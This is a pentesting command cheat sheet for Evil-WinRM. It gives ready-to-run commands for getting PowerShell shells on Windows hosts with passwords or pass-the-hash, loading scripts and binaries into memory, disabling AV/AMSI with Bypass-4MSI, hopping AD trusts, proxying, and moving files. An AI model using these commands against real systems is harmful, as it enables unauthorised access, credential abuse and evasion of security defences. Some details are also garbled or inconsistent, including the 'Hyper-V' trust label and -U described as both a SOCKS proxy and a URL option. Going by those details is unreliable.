# Introduction
+ Evil-WinRM is a Ruby WinRM shell tailored for pentesting — gives a full interactive PowerShell session over port 5985/5986.
+ Loads custom PowerShell scripts (-s), local EXEs into memory (-e), and can ride AD trusts (-r) or SOCKS proxies transparently.
+ Common way to turn WinRM credentials (or (Pwn3d!) in nxc output) into a real shell.

# Commands
1. **Open a shell with username and password:**
```bash
$ evil-winrm -i 192.168.1.10 -u administrator -p 'Passw0rd!'
```

2. **Pass-the-hash with NTLM:**
```bash
$ evil-winrm -i 192.168.1.10 -u administrator -H '31d6cfe0d16ae931b73c59d7e0c089c0'
```

3. **Load PowerShell scripts and EXEs from local dirs — use `menu` inside the shell:**
```bash
$ evil-winrm -i 192.168.1.10 -u admin -p 'Passw0rd!' -s /opt/psscripts -e /opt/binaries
```
+ inside: `PS> menu` lists loaded scripts, `PS> Bypass-4MSI` disables AV/AMSI, e.g. `psusername` style functions run from .ps1 files directly.
+ EXEs are uploaded to memory with `invoke-binary` from the -e dir (no disk copy needed).

4. **HTTPS WinRM and a hostname (needed for AD trust usage):**
```bash
$ evil-winrm -i dc.corp.local -u admin -p 'Passw0rd!' -S
```
+ `-S` forces ssl (5986), `-P` chooses a nonstandard port.

5. **Hyper-V / AD trust attack (-r realm) — hop across trusts:**
```bash
$ evil-winrm -i 192.168.1.10 -u admin -p 'Passw0rd!' -r corp.local
```

6. **SOCKS proxy support (e.g. through a tunnel):**
```bash
$ evil-winrm -i 10.10.10.5 -u admin -p 'Passw0rd!' -U socks5:127.0.0.1:1080
```

## Options
+ *-i / -u / -p*  : target IP, user (user@domain for domain accounts), password.
+ *-H*            : NTLM hash for pass-the-hash.
+ *-s*            : directory of .ps1 PowerShell scripts to load.
+ *-e*            : directory of .exe files to run in memory.
+ *-r*            : Kerberos realm (AD trust usage).
+ *-U*            : custom URL / proxy endpoint for WinRM.
+ *-c / -k*       : use a certificate and key for smart-card style auth.

## Notes
+ On Kali: `apt install evil-winrm`; anywhere with Ruby: `gem install evil-winrm`.
+ Arch: install via AUR (`yay -S evil-winrm`) or `gem install evil-winrm`.
+ `evil-winrm-py` is a Python port with the same CLI flags if Ruby causes trouble.
+ Check `5985/tcp` (http) and `5986/tcp` (https) are open; nmap scripts `http-winrm-*` help.
+ Upload/download inside the shell with `upload file c:\\Temp\\` and `download c:\\Temp\\file file`.
